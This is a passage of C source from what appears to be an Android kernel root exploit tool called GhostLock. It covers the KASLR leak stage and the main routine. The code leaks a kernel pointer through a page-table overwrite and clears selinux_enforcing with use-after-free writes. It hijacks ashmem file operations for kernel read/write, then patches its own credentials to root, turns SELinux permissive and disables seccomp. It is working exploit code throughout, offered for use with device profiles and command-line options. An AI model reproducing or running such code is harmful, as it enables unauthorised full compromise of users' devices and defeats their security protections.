        waited++;
    }
    if (!atomic_load(&consumer_done)) {
        bad("pi chain walk is spinning; leaving live child B %d alive (normal reboot required)",
            (int)b);
        return 2;
    }
    g_pgd_active = 0;
    if (g_stamp_hit < 0) {
        bad("pgd write did not land; leaving live child B %d alive (normal reboot required)",
            (int)b);
        return 2;
    }
    good("pgd overwritten, stamp offset %d", g_stamp_offset);
    stage("kbase.leak");

    size_t left = filler;
    while (left) {
        size_t want = left > sizeof(fillbuf) ? sizeof(fillbuf) : left;
        ssize_t n = read(dp[0], fillbuf, want);
        if (n <= 0) {
            bad("pipe drain failed, errno %d; leaving live child B %d alive (normal reboot required)",
                errno, (int)b);
            return 2;
        }
        left -= (size_t)n;
    }
    struct pollfd pfd;
    pfd.fd = dp[0];
    pfd.events = POLLIN;
    pfd.revents = 0;
    int pr = poll(&pfd, 1, 3000);
    if (pr <= 0) {
        bad("live child did not write the leak, poll %d; leaving live child B %d alive (normal reboot required)",
            pr, (int)b);
        return 2;
    }
    uint64_t val = 0;
    ssize_t got = read(dp[0], &val, 8);
    if (got != 8) {
        bad("leak read got %zd, errno %d; leaving live child B %d alive (normal reboot required)",
            got, errno, (int)b);
        return 2;
    }
    uint64_t anchor = 0xffffff8008b52d00ull; /* ashmem_ioctl link */
    if (val < 0xffffff8000000000ull || val >= 0xfffffffffffff000ull) {
        bad("leaked value 0x%llx is not a kernel pointer; leaving live child B %d alive (normal reboot required)",
            GL_A(val), (int)b);
        return 2;
    }
    uint64_t slide = val - anchor;
    if ((slide & 0xfffull) != 0 || slide > 0x2000000000ull) {
        bad("leaked value 0x%llx gives an invalid slide 0x%llx; leaving live child B %d alive (normal reboot required)",
            GL_A(val), GL_A(slide), (int)b);
        return 2;
    }
    g_pgd_slide = slide;
    good("kaslr slide 0x%llx (ashmem_ioctl runtime 0x%llx) in %.1f ms",
         GL_A(slide), GL_A(val), (double)(now_ms() - stage_start));
    return 1;
}

int main(int argc, char **argv) {
    if (argc >= 1 && gl_shell_invoked_as_su(argv[0]))
        return root_su(argc, argv);
    if (argc >= 2 && !strcmp(argv[1], "--client"))
        return root_client(argc, argv);
    if (argc == 2 && !strcmp(argv[1], "--shell"))
        return root_su(1, argv);

    setvbuf(stderr, NULL, _IONBF, 0);
    g_log_start_ms = now_ms();
    int no_shell = 0;
    int check_only = 0;
    int leak_only = 0;
    int kbase_only = 0;
    int apatch = 0;
    int want_menu = 0;
    if (argc == 2 && !strcmp(argv[1], "--menu")) {
        int opened = root_menu();
        if (opened >= 0)
            return opened;
        want_menu = 1;
    } else {
        for (int i = 1; i < argc; i++) {
            if (!strcmp(argv[i], "--profiles")) {
                gl_profile_list();
                return 0;
            }
            if (!strcmp(argv[i], "--no-shell")) {
                no_shell = 1;
                continue;
            }
            if (!strcmp(argv[i], "--check")) {
                check_only = 1;
                continue;
            }
            if (!strcmp(argv[i], "--leak-only")) {
                leak_only = 1;
                continue;
            }
            if (!strcmp(argv[i], "--kbase")) {
                kbase_only = 1;
                continue;
            }
            if (!strcmp(argv[i], "--apatch")) {
                apatch = 1;
                continue;
            }
            if (!strcmp(argv[i], "--slide") && i + 1 < argc) {
                g_forced_slide = strtoull(argv[++i], 0, 0);
                g_has_forced_slide = 1;
                continue;
            }
            usage(argv[0]);
            return 64;
        }
    }

    struct gl_runtime runtime;
    char profile_error[512] = {0};
    if (!gl_runtime_read(&runtime, profile_error, sizeof(profile_error))) {
        bad("cannot identify this device, %s", profile_error);
        return 64;
    }
    if (!gl_profile_select(NULL, &runtime, &g_profile, profile_error,
                              sizeof(profile_error)) ||
        !validate_loaded_profile(profile_error, sizeof(profile_error))) {
        bad("no profile for this kernel, %s", profile_error);
        gl_runtime_print(&runtime);
        gl_profile_explain(&runtime);
        return 64;
    }
    gl_profile_print(&g_profile, &runtime);
    g_dmap_mode = g_profile.exploit.dmap_leak ? 1 : 0;
    g_task_seccomp_off = g_profile.layout.task_seccomp_off;
    if (g_profile.layout.mm_obj_size)
        g_mm_obj_size = g_profile.layout.mm_obj_size;
    if (check_only) {
#if STAMP_SWEEP_METHODS
        report_perf_access();
#endif
        return 0;
    }

    if (kbase_only) {
        if (leak_only) {
            if (!run_kbase_stage())
                return 2;
            g_forced_slide = g_pgd_slide;
            g_has_forced_slide = 1;
        } else {
            /* One-shot: run the KASLR stage in a child that stays alive with
             * its threads/pgd-hijacked child, then re-exec ourselves with the
             * leaked slide so the root stage starts from a completely clean
             * process image. */
            uint64_t slide = 0;
            uint64_t b_child = 0;
            int have_result = 0;
            pid_t child = -1;
            for (int attempt = 1; attempt <= 3; attempt++) {
                int pfd[2];
                if (pipe(pfd)) {
                    bad("oneshot pipe failed, errno %d", errno);
                    return 2;
                }
                child = fork();
                if (child < 0) {
                    bad("oneshot fork failed, errno %d", errno);
                    close(pfd[0]);
                    close(pfd[1]);
                    return 2;
                }
                if (child == 0) {
                    close(pfd[0]);
                    /* Keep the kbase stage (and its pinned live child) out of
                     * the app's session/process group so soft reboot's
                     * framework teardown does not kill it with a fake PGD. */
                    setsid();
                    int ok = run_kbase_stage();
                    if (ok == 1) {
                        uint64_t msg[2] = {g_pgd_slide, (uint64_t)(uint32_t)g_live_child_pid};
                        ssize_t n = write(pfd[1], msg, sizeof(msg));
                        (void)n;
                    } else if (ok == 2) {
                        /* Keep the kbase child and B alive: B has the fake PGD
                         * and must never reach exit_mmap(). The parent sees
                         * GL_SLIDE_BAD and reports a normal-reboot recovery. */
                        uint64_t msg[2] = {GL_SLIDE_BAD, (uint64_t)(uint32_t)g_live_child_pid};
                        ssize_t n = write(pfd[1], msg, sizeof(msg));
                        (void)n;
                        close(pfd[1]);
                        bad("kbase failed after PGD attempt; holding child %d and live child B %d alive (normal reboot required)",
                            (int)getpid(), (int)g_live_child_pid);
                        int dn = open("/dev/null", O_RDWR);
                        if (dn >= 0) {
                            dup2(dn, 0);
                            dup2(dn, 1);
                            dup2(dn, 2);
                            if (dn > 2)
                                close(dn);
                        }
                        for (;;)
                            pause();
                    }
                    close(pfd[1]);
                    if (ok != 1)
                        _exit(1);
                    int dn = open("/dev/null", O_RDWR);
                    if (dn >= 0) {
                        dup2(dn, 0);
                        dup2(dn, 1);
                        dup2(dn, 2);
                        if (dn > 2)
                            close(dn);
                    }
                    for (;;)
                        pause();
                    _exit(0);
                }
                close(pfd[1]);
                uint64_t msg[2] = {0, 0};
                size_t got_total = 0;
                while (got_total < sizeof(msg)) {
                    ssize_t r = read(pfd[0], (char *)msg + got_total, sizeof(msg) - got_total);
                    if (r < 0 && errno == EINTR)
                        continue;
                    if (r <= 0)
                        break;
                    got_total += (size_t)r;
                }
                close(pfd[0]);
                if (got_total == sizeof(msg)) {
                    if (msg[0] == GL_SLIDE_BAD) {
                        bad("oneshot kbase failed after PGD overwrite (live child B %llu left alive); normal reboot required (do not force-stop)",
                            (unsigned long long)msg[1]);
                        return 8;
                    }
                    slide = msg[0];
                    b_child = msg[1];
                    have_result = 1;
                    break;
                }
                int wst = 0;
                pid_t wr = waitpid(child, &wst, WNOHANG);
                if (wr == 0) {
                    bad("oneshot kbase attempt %d failed but child %d is still alive; leaving it and live child B alive (normal reboot required)",
                        attempt, (int)child);
                    return 8;
                }
                while (wr < 0 && errno == EINTR)
                    wr = waitpid(child, &wst, WNOHANG);
                child = -1;
                slide = 0;
                b_child = 0;
                if (attempt < 3) {
                    bad("oneshot kbase attempt %d failed, retrying", attempt);
                    sleep(1);
                }
            }
            if (!have_result || child <= 0) {
                bad("oneshot kbase child did not return a slide after 3 attempts");
                return 2;
            }
            char child_pid_str[32];
            snprintf(child_pid_str, sizeof(child_pid_str), "%d", (int)child);
            setenv("GHOSTLOCK_KBASE_CHILD", child_pid_str, 1);
            if (b_child > 1) {
                char b_pid_str[32];
                snprintf(b_pid_str, sizeof(b_pid_str), "%llu",
                         (unsigned long long)b_child);
                setenv("GHOSTLOCK_KBASE_B_CHILD", b_pid_str, 1);
            }
            char slide_str[32];
            snprintf(slide_str, sizeof(slide_str), "0x%llx", (unsigned long long)slide);
            char *new_argv[64];
            int n = 0;
            new_argv[n++] = argv[0];
            new_argv[n++] = "--slide";
            new_argv[n++] = slide_str;
            for (int i = 1; i < argc && n < 62; i++) {
                if (!strcmp(argv[i], "--kbase"))
                    continue;
                new_argv[n++] = argv[i];
            }
            new_argv[n] = NULL;
            execv("/proc/self/exe", new_argv);
            bad("oneshot execv failed, errno %d", errno);
            return 2;
        }
    }
    if (!relocate_profile_for_kaslr())
        return 2;
    if (leak_only) {
        good("kaslr slide 0x%llx",
             (unsigned long long)(g_profile.addr.kernel_image_base - 0xffffff8008080000ull));
        if (kbase_only)
            for (;;)
                sleep(3600);
        return 0;
    }

    if (!strcmp(g_profile.exploit.path, "tty-ldisc-callgadget-v1")) {
        if (g_profile.layout.mm_obj_size)
            g_mm_obj_size = g_profile.layout.mm_obj_size;
        g_reclaim_fill = gl_ldisc_fill_page;
        if (!prepare_reclaimed_page()) {
            bad("cannot prepare a writable kernel page");
            return 2;
        }
        return gl_ldisc_root(&runtime, no_shell, want_menu);
    }

    /* One-shot kbase runs in an isolated child process, so this process is
     * clean here. Keep stage 0 futex words and reset synchronization state. */
    uint64_t root_start = now_ms();
    g_futex_stage = 0;
    reset_stage_state();
    if (!prepare_stack_stamp()) {
#if STAMP_SWEEP_METHODS
        if (!g_stamp_exhausted)
#endif
            bad("cannot open the stamping socket, errno %d", errno);
        return 2;
    }

#if GL_ION_AVAILABLE
    if (!strcmp(g_profile.exploit.path, "ion-phys-v1")) {
        if (!gl_ion_prepare_page()) {
            bad("cannot prepare the ion carrier page");
            return 2;
        }
    } else
#endif
    if (!prepare_reclaimed_page()) {
        bad("cannot prepare a writable kernel page");
        return 2;
    }
    stage("root.reclaim");

    /* When running in an app domain, /dev/ashmem is SELinux-denied until we
     * clear selinux_enforcing. Do that with four one-byte UAF writes (the
     * parent pointer value has a zero low byte), then open /dev/ashmem. */
    errno = 0;
    int pre_ashmem = open("/dev/ashmem", O_RDWR | O_CLOEXEC);
    if (pre_ashmem >= 0) {
        close(pre_ashmem);
    } else if (errno == EACCES) {
        info("cannot open /dev/ashmem before fops patch (errno %d); clearing selinux_enforcing", errno);
        for (unsigned i = 0; i < RECLAIM_WRITE_SLOT_COUNT; i++) {
            if (!perform_preset_write(g_last_page_base, SELINUX_ENFORCING + i, i)) {
                bad("failed to clear selinux_enforcing");
                return 2;
            }
        }
        good("selinux_enforcing cleared via UAF writes");
    } else {
        info("pre-open /dev/ashmem errno %d, continuing", errno);
    }

    g_futex_stage = 5;
    reset_stage_state();
    make_reclaimed_write_payload(ASHMEM_MISC_FOPS);
    stamp_fill(STAMP_LEN, STAMP_NICE_A);
    int hit = run_stamp_cycle();
    if (hit < 0)
        hit = find_fake_fops_word(STAMP_FOPS_WITNESS, ASHMEM_MISC_FOPS);
    if (hit < 0) {
        bad("write did not land, reboot the device");
        return 6;
    }
    good("fops overwritten, stamp offset %d", g_stamp_offset);
    int afd = open("/dev/ashmem", O_RDWR | O_CLOEXEC);
    if (afd < 0) {
        bad("cannot open /dev/ashmem, errno %d", errno);
        return 5;
    }
    gl_word check = 0;
    if (!kernel_read_word(afd, g_fake_fops + FOPS_READ, &check) ||
        check != fops_fn(CONFIGFS_READ_FILE)) {
        bad("kernel read came back 0x%llx, errno %d", GL_A(check), errno);
        hold_reclaim("kernel read failed after fops overwrite");
    }
    good("kernel read and write live");
    stage("root.krw");
#if GL_KERNEL64
    repair_fake_fops(afd);
#endif

    if (!validate_runtime_profile(afd)) {
        bad("profile does not match this kernel");
        hold_reclaim("profile does not match this kernel");
    }

    if (!prepare_root_listener()) {
        bad("no command socket");
        hold_reclaim("no command socket");
    }

    g_krw_fd = afd;
    stage("root.cred");
    gl_word current_task = find_current_task(afd);
    if (!current_task) {
        bad("cannot find this task in the task list");
        hold_reclaim("cannot find this task in the task list");
    }
    if (!patch_task_credentials(afd, current_task, (uint32_t)getuid(), (uint32_t)getgid())) {
        bad("credential patch failed for task 0x%llx", GL_A(current_task));
        hold_reclaim("credential patch failed for current task");
    }
    set_selinux_permissive(afd);
    if (getuid() != 0 || geteuid() != 0)
        return 3;

    if (g_task_seccomp_off && !disable_current_seccomp(afd, current_task))
        bad("could not clear seccomp for current task");

    protect_kbase_tree();
    root_kbase_tree(afd);

    int apatch_ok = 1;
    if (apatch) {
        stage("root.apatch");
        apatch_ok = setup_apatch();
    }

    if (apatch) {
        stage("root.restore");
        int restored = restore_ashmem_misc_fops(afd);
        if (restored) {
            restore_selinux_enforcing(afd);
            good("root stage finished in %.1f ms", (double)(now_ms() - root_start));
            return apatch_ok ? 0 : 7;
        }
        bad("ashmem fops restore failed; holding the reclaim with GhostLock daemon");
    }

    int finish_rc = gl_finish_root(&runtime, no_shell, want_menu);
    if (apatch && !apatch_ok)
        return 7;
    return finish_rc;
}
